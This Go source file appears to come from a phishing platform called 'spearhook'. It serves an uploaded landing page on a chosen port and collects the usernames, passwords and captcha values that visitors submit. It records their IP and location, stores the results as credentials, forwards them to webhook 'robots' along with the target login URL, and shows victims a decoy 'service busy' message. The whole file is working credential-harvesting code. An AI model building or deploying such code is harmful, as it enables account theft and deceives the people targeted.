package platform

import (
	"context"
	"crypto/tls"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"mime/multipart"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"time"

	"spearhook/config"
	"spearhook/models"
	"spearhook/platform/ipguard"
	"spearhook/utils"
)

const (
	// NativeContainerIDPrefix marks a ContainerID managed by the built-in Go runtime.
	NativeContainerIDPrefix = "native:"
	// NativeRuntimeLogName is the log file under data/local_apps/project_<id>/.
	NativeRuntimeLogName = "runtime.log"
)

// ErrNativeProjectAlreadyRunning is returned when starting a project whose
// listener is already running in this process.
var ErrNativeProjectAlreadyRunning = errors.New("project runtime is already running")

// MakeNativeContainerID encodes a project ID in the ContainerID field.
func MakeNativeContainerID(projectID uint) string {
	return fmt.Sprintf("%s%d", NativeContainerIDPrefix, projectID)
}

// ParseNativeContainerID extracts a project ID from a native ContainerID.
func ParseNativeContainerID(containerID string) (uint, bool) {
	if !strings.HasPrefix(containerID, NativeContainerIDPrefix) {
		return 0, false
	}
	var id uint
	if _, err := fmt.Sscanf(strings.TrimPrefix(containerID, NativeContainerIDPrefix), "%d", &id); err != nil || id == 0 {
		return 0, false
	}
	return id, true
}

// IsNativeContainerID reports whether containerID refers to a built-in runtime.
func IsNativeContainerID(containerID string) bool {
	_, ok := ParseNativeContainerID(containerID)
	return ok
}

type nativeProjectInstance struct {
	projectID   uint
	projectName string
	loginURL    string
	server      *http.Server
	listener    net.Listener
	html        []byte

	logMu   sync.Mutex
	logFile *os.File
}

func (inst *nativeProjectInstance) logf(format string, args ...any) {
	message := fmt.Sprintf("[%s] %s\n", time.Now().Format(time.RFC3339), fmt.Sprintf(format, args...))
	inst.logMu.Lock()
	defer inst.logMu.Unlock()
	if inst.logFile != nil {
		_, _ = inst.logFile.WriteString(message)
	}
}

func (inst *nativeProjectInstance) closeLog() {
	inst.logMu.Lock()
	defer inst.logMu.Unlock()
	if inst.logFile != nil {
		_ = inst.logFile.Close()
		inst.logFile = nil
	}
}

// NativeProjectManager owns all in-process project listeners.
type NativeProjectManager struct {
	mu        sync.Mutex
	instances map[uint]*nativeProjectInstance
}

func NewNativeProjectManager() *NativeProjectManager {
	return &NativeProjectManager{instances: make(map[uint]*nativeProjectInstance)}
}

var defaultNativeManager = NewNativeProjectManager()

// IsRunning reports whether the project currently has a live listener.
func (m *NativeProjectManager) IsRunning(projectID uint) bool {
	m.mu.Lock()
	defer m.mu.Unlock()
	_, ok := m.instances[projectID]
	return ok
}

// IsNativeProjectRunning reports whether the default manager runs projectID.
func IsNativeProjectRunning(projectID uint) bool {
	return defaultNativeManager.IsRunning(projectID)
}

func (m *NativeProjectManager) bind(inst *nativeProjectInstance, port uint) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	if _, exists := m.instances[inst.projectID]; exists {
		return ErrNativeProjectAlreadyRunning
	}
	for _, other := range m.instances {
		if other.projectID != inst.projectID && other.listener != nil {
			if tcpAddr, ok := other.listener.Addr().(*net.TCPAddr); ok && uint(tcpAddr.Port) == port {
				return &LocalProjectError{Status: 409, Message: fmt.Sprintf("port %d is already used by project #%d", port, other.projectID)}
			}
		}
	}
	address := fmt.Sprintf("0.0.0.0:%d", port)
	listener, err := net.Listen("tcp", address)
	if err != nil {
		return &LocalProjectError{Status: 409, Message: fmt.Sprintf("port %d is unavailable: %v", port, err)}
	}
	inst.listener = listener
	m.instances[inst.projectID] = inst
	return nil
}

func (m *NativeProjectManager) stop(projectID uint) bool {
	m.mu.Lock()
	inst, ok := m.instances[projectID]
	if ok {
		delete(m.instances, projectID)
	}
	m.mu.Unlock()
	if !ok {
		return false
	}
	stopInstance(inst)
	return true
}

func stopInstance(inst *nativeProjectInstance) {
	if inst == nil {
		return
	}
	inst.logf("stopping native runtime")
	if inst.server != nil {
		ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
		err := inst.server.Shutdown(ctx)
		cancel()
		if err != nil {
			inst.logf("shutdown error: %v", err)
			_ = inst.server.Close()
		}
	} else if inst.listener != nil {
		_ = inst.listener.Close()
	}
	inst.logf("native runtime stopped")
	inst.closeLog()
}

func (m *NativeProjectManager) shutdownAll() {
	m.mu.Lock()
	instances := make([]*nativeProjectInstance, 0, len(m.instances))
	for id, inst := range m.instances {
		instances = append(instances, inst)
		delete(m.instances, id)
	}
	m.mu.Unlock()
	for _, inst := range instances {
		stopInstance(inst)
	}
}

// StartNativeProject validates the project, renders the landing page and starts
// an in-process HTTP(S) listener on the project's port.
func StartNativeProject(project *models.Project) error {
	if project == nil {
		return &LocalProjectError{Status: 400, Message: "project is required"}
	}
	if NormalizedProjectRunMode(project.RunMode) != models.ProjectRunModeLocal {
		return &LocalProjectError{Status: 400, Message: "project is configured for Docker; use Docker runtime"}
	}
	if project.Port == 0 {
		project.Port = 8080
	}
	if err := ValidatePublicPort(project.Port); err != nil {
		return &LocalProjectError{Status: 400, Message: err.Error()}
	}
	if strings.TrimSpace(project.HtmlFilePath) == "" {
		return &LocalProjectError{Status: 400, Message: "no HTML file uploaded"}
	}
	if _, err := os.Stat(project.HtmlFilePath); err != nil {
		return &LocalProjectError{Status: 400, Message: fmt.Sprintf("HTML file not found: %v", err)}
	}
	project.FrontendRoute = NormalizeRoutePath(project.FrontendRoute, "/")
	project.ContainerRoute = NormalizeRoutePath(project.ContainerRoute, "/api/submit")

	var certificate tls.Certificate
	if project.UseHTTPS {
		if !HasProjectSSLCert(*project) {
			return &LocalProjectError{Status: 400, Message: "HTTPS is enabled but the project has no certificate/key"}
		}
		loaded, err := tls.LoadX509KeyPair(strings.TrimSpace(project.SSLCertPath), strings.TrimSpace(project.SSLKeyPath))
		if err != nil {
			return &LocalProjectError{Status: 400, Message: "invalid SSL certificate/key: " + err.Error()}
		}
		certificate = loaded
	}

	if defaultNativeManager.IsRunning(project.ID) {
		return ErrNativeProjectAlreadyRunning
	}

	rendered, err := utils.RenderProjectHTMLFile(project.HtmlFilePath, ProjectHTMLVars(project))
	if err != nil {
		return &LocalProjectError{Status: 400, Message: "failed to render HTML: " + err.Error()}
	}

	inst := &nativeProjectInstance{
		projectID:   project.ID,
		projectName: project.Name,
		loginURL:    project.LoginURL,
		html:        rendered,
	}
	frontendRoute := project.FrontendRoute
	containerRoute := project.ContainerRoute
	inst.server = &http.Server{
		Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Access-Control-Allow-Origin", "*")
			w.Header().Set("Access-Control-Allow-Headers", "Content-Type, Authorization")
			w.Header().Set("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
			if r.Method == http.MethodOptions {
				w.WriteHeader(http.StatusNoContent)
				return
			}
			inst.serveRoute(w, r, frontendRoute, containerRoute)
		}),
		ReadHeaderTimeout: 10 * time.Second,
	}

	appDir := LocalProjectAppDir(project.ID)
	if err := os.MkdirAll(appDir, 0755); err != nil {
		return &LocalProjectError{Status: 500, Message: "failed to create runtime directory: " + err.Error()}
	}
	logPath := LocalProjectLogPath(project.ID)
	if logFile, err := os.OpenFile(logPath, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644); err == nil {
		inst.logFile = logFile
	} else {
		log.Printf("[NativeRuntime] failed to open log %s: %v", logPath, err)
	}

	if err := defaultNativeManager.bind(inst, project.Port); err != nil {
		inst.closeLog()
		return err
	}

	go func() {
		var serveErr error
		if project.UseHTTPS {
			tlsConfig := &tls.Config{Certificates: []tls.Certificate{certificate}, MinVersion: tls.VersionTLS12}
			serveErr = inst.server.Serve(tls.NewListener(inst.listener, tlsConfig))
		} else {
			serveErr = inst.server.Serve(inst.listener)
		}
		if serveErr != nil && !errors.Is(serveErr, http.ErrServerClosed) {
			inst.logf("serve error: %v", serveErr)
			log.Printf("[NativeRuntime] project %d serve error: %v", inst.projectID, serveErr)
		}
	}()

	scheme := "http"
	if project.UseHTTPS {
		scheme = "https"
	}
	inst.logf("native runtime listening on %s://0.0.0.0:%d (route=%s submit=%s)", scheme, project.Port, project.FrontendRoute, project.ContainerRoute)
	log.Printf("[NativeRuntime] project #%d %s listening on %s://0.0.0.0:%d", project.ID, project.Name, scheme, project.Port)

	project.ContainerStatus = models.ContainerStatusRunning
	project.ContainerID = MakeNativeContainerID(project.ID)
	project.ContainerLog = fmt.Sprintf("内置运行已启动\n监听: %s://0.0.0.0:%d\n日志: %s", scheme, project.Port, logPath)
	project.BuildStatus = models.BuildStatusSuccess
	if db := config.GetDB(); db != nil && project.ID > 0 {
		if err := db.Model(&models.Project{}).Where("id = ?", project.ID).Updates(map[string]any{
			"flask_status": project.ContainerStatus,
			"container_id": project.ContainerID,
			"flask_log":    project.ContainerLog,
			"build_status": project.BuildStatus,
		}).Error; err != nil {
			inst.logf("failed to save running state: %v", err)
			defaultNativeManager.stop(project.ID)
			return &LocalProjectError{Status: 500, Message: "failed to save running state: " + err.Error()}
		}
	}
	return nil
}

// StopNativeProject stops the listener and marks the project stopped in DB.
func StopNativeProject(projectID uint) error {
	defaultNativeManager.stop(projectID)
	if db := config.GetDB(); db != nil && projectID > 0 {
		var project models.Project
		if err := db.First(&project, projectID).Error; err == nil {
			project.ContainerStatus = models.ContainerStatusStopped
			project.ContainerID = ""
			project.ContainerLog = "内置运行已停止"
			if err := db.Save(&project).Error; err != nil {
				return &LocalProjectError{Status: 500, Message: "failed to save stopped state"}
			}
		}
	}
	return nil
}

// RestartNativeProject stops any existing listener and starts a new one,
// re-rendering the landing HTML and reloading SSL certificates.
func RestartNativeProject(project *models.Project) error {
	if project == nil {
		return &LocalProjectError{Status: 400, Message: "project is required"}
	}
	defaultNativeManager.stop(project.ID)
	if err := StartNativeProject(project); err != nil {
		if db := config.GetDB(); db != nil && project.ID > 0 {
			project.ContainerStatus = models.ContainerStatusStopped
			project.ContainerID = ""
			project.ContainerLog = "内置运行重启失败: " + err.Error()
			_ = db.Save(project).Error
		}
		return err
	}
	return nil
}

// RestoreRunningNativeProjects re-starts listeners for projects that were
// running before the process exited. Failures are logged per project and never
// block startup.
func RestoreRunningNativeProjects() int {
	db := config.GetDB()
	if db == nil {
		return 0
	}
	var projects []models.Project
	if err := db.Where("run_mode = ? AND flask_status = ?", models.ProjectRunModeLocal, models.ContainerStatusRunning).
		Order("id ASC").Find(&projects).Error; err != nil {
		log.Printf("[NativeRuntime] failed to query running projects: %v", err)
		return 0
	}
	restored := 0
	for i := range projects {
		project := projects[i]
		err := StartNativeProject(&project)
		if errors.Is(err, ErrNativeProjectAlreadyRunning) {
			restored++
			continue
		}
		if err != nil {
			log.Printf("[NativeRuntime] failed to restore project #%d %s: %v", project.ID, project.Name, err)
			_ = db.Model(&models.Project{}).Where("id = ?", project.ID).Updates(map[string]any{
				"flask_status": models.ContainerStatusStopped,
				"container_id": "",
				"flask_log":    "内置运行自动恢复失败: " + err.Error(),
			}).Error
			continue
		}
		restored++
	}
	if restored > 0 {
		log.Printf("[NativeRuntime] restored %d running project(s)", restored)
	}
	return restored
}

// ShutdownAll stops every in-process listener without changing DB state so the
// next boot can restore them.
func ShutdownAll() {
	defaultNativeManager.shutdownAll()
}

func (inst *nativeProjectInstance) serveRoute(w http.ResponseWriter, r *http.Request, frontendRoute, containerRoute string) {
	reqPath := r.URL.Path
	if reqPath == "/_fp_health" {
		inst.handleHealth(w, r)
		return
	}
	if reqPath == containerRoute && (r.Method == http.MethodPost || containerRoute != frontendRoute) {
		inst.handleSubmit(w, r)
		return
	}
	if reqPath == frontendRoute || frontendRoute == "/" {
		inst.handleFrontend(w, r)
		return
	}
	http.NotFound(w, r)
}

func (inst *nativeProjectInstance) handleFrontend(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet && r.Method != http.MethodHead {
		w.Header().Set("Allow", "GET, HEAD, OPTIONS")
		writeNativeJSON(w, http.StatusMethodNotAllowed, map[string]any{"error": "method not allowed"})
		return
	}
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.Header().Set("Cache-Control", "no-cache, no-store, must-revalidate, max-age=0")
	w.WriteHeader(http.StatusOK)
	if r.Method == http.MethodGet {
		_, _ = w.Write(inst.html)
	}
}

func (inst *nativeProjectInstance) handleHealth(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet && r.Method != http.MethodHead {
		w.Header().Set("Allow", "GET, HEAD, OPTIONS")
		writeNativeJSON(w, http.StatusMethodNotAllowed, map[string]any{"error": "method not allowed"})
		return
	}
	writeNativeJSON(w, http.StatusOK, map[string]any{
		"status":       "ok",
		"project_id":   inst.projectID,
		"project_name": inst.projectName,
	})
}

func (inst *nativeProjectInstance) handleSubmit(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		w.Header().Set("Allow", "POST, OPTIONS")
		writeNativeJSON(w, http.StatusMethodNotAllowed, map[string]any{"error": "method not allowed"})
		return
	}
	fields := parseSubmissionFields(r)
	username := fields["username"]
	password := fields["password"]
	captcha := fields["captchavalue"]
	submissionID := fields["submission_id"]
	eventID := fields["event_id"]
	stage := fields["stage"]

	sourceIP := requestSourceIP(r)
	db := config.GetDB()
	if db == nil {
		inst.logf("submit rejected: database not initialized")
		writeNativeJSON(w, http.StatusInternalServerError, map[string]any{"error": "database not initialized"})
		return
	}
	if sourceIP != "" && ipguard.IsBlacklisted(db, sourceIP) {
		inst.logf("submit from %s rejected: IP is blacklisted", sourceIP)
		writeNativeJSON(w, http.StatusForbidden, map[string]any{"error": "IP is blacklisted"})
		return
	}

	ipLocation := utils.LookupIPLocation(sourceIP)
	credential := models.Credential{
		ProjectID:    inst.projectID,
		Username:     username,
		Password:     password,
		IPAddress:    sourceIP,
		IPLocation:   ipLocation,
		CaptchaValue: captcha,
	}
	if err := db.Create(&credential).Error; err != nil {
		inst.logf("failed to save credential: %v", err)
		writeNativeJSON(w, http.StatusInternalServerError, map[string]any{"error": "failed to save credential"})
		return
	}

	eventFields := make(map[string]any, len(fields)+4)
	for k, v := range fields {
		eventFields[k] = v
	}
	eventFields["username"] = username
	eventFields["password"] = password
	eventFields["captchavalue"] = captcha
	eventFields["ip_address"] = sourceIP
	eventFields["submission_id"] = submissionID
	eventFields["event_id"] = eventID
	eventFields["stage"] = stage

	if _, err := RecordCredentialSubmission(db, CredentialSubmissionInput{
		ProjectID:    inst.projectID,
		SubmissionID: submissionID,
		EventID:      eventID,
		Stage:        stage,
		Fields:       eventFields,
		IPAddress:    sourceIP,
		IPLocation:   ipLocation,
		UserAgent:    r.UserAgent(),
		Referer:      r.Referer(),
		Source:       "native",
		ContentType:  r.Header.Get("Content-Type"),
	}); err != nil {
		inst.logf("failed to record submission event: %v", err)
	}

	loggedStage := strings.TrimSpace(stage)
	if loggedStage == "" {
		if strings.TrimSpace(captcha) != "" {
			loggedStage = "captcha"
		} else {
			loggedStage = "credentials"
		}
	}
	inst.logf("credential #%d saved from %s (stage=%s)", credential.ID, sourceIP, loggedStage)

	event := RobotNotifyEvent{
		ProjectName: inst.projectName,
		Username:    username,
		Password:    password,
		Captcha:     captcha,
		LoginURL:    inst.loginURL,
	}
	go func() {
		defer func() {
			if rec := recover(); rec != nil {
				inst.logf("webhook notification panic: %v", rec)
			}
		}()
		notifyDB := config.GetDB()
		if notifyDB == nil {
			return
		}
		logs := NotifyProjectRobots(notifyDB, inst.projectID, event)
		for _, entry := range logs {
			if entry.Status != models.RobotPushStatusSuccess {
				inst.logf("webhook push failed for robot #%d (%s): %s", entry.RobotID, entry.RobotName, entry.ErrorMessage)
			}
		}
	}()

	writeNativeJSON(w, http.StatusOK, map[string]any{"message": "服务繁忙 请稍后再试!"})
}

func parseSubmissionFields(r *http.Request) map[string]string {
	result := map[string]string{}
	contentType := strings.ToLower(strings.TrimSpace(r.Header.Get("Content-Type")))
	if strings.HasPrefix(contentType, "application/json") {
		var data map[string]any
		decoder := json.NewDecoder(io.LimitReader(r.Body, 1<<20))
		decoder.UseNumber()
		if err := decoder.Decode(&data); err == nil {
			for key, value := range data {
				if value == nil {
					continue
				}
				result[key] = fmt.Sprint(value)
			}
		}
		return result
	}

	if strings.HasPrefix(contentType, "multipart/form-data") {
		if err := r.ParseMultipartForm(32 << 20); err != nil && !errors.Is(err, multipart.ErrMessageTooLarge) {
			r.Form = make(map[string][]string)
			r.PostForm = make(map[string][]string)
		}
	} else {
		_ = r.ParseForm()
	}
	for key := range r.Form {
		result[key] = r.FormValue(key)
	}
	if r.MultipartForm != nil {
		for key, values := range r.MultipartForm.Value {
			if len(values) > 0 {
				result[key] = values[0]
			}
		}
	}
	return result
}

func requestSourceIP(r *http.Request) string {
	if forwarded := r.Header.Get("X-Forwarded-For"); strings.TrimSpace(forwarded) != "" {
		if ip := NormalizeSubmittedIP(strings.Split(forwarded, ",")[0]); ip != "" {
			return ip
		}
	}
	if realIP := r.Header.Get("X-Real-IP"); strings.TrimSpace(realIP) != "" {
		if ip := NormalizeSubmittedIP(realIP); ip != "" {
			return ip
		}
	}
	if ip := NormalizeSubmittedIP(r.RemoteAddr); ip != "" {
		return ip
	}
	return ""
}

func writeNativeJSON(w http.ResponseWriter, status int, payload map[string]any) {
	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	w.WriteHeader(status)
	_ = json.NewEncoder(w).Encode(payload)
}

// NativeRuntimeLogTail reads the runtime log file for a project (if present).
func NativeRuntimeLogPath(projectID uint) string {
	return filepath.Join(LocalProjectAppDir(projectID), NativeRuntimeLogName)
}
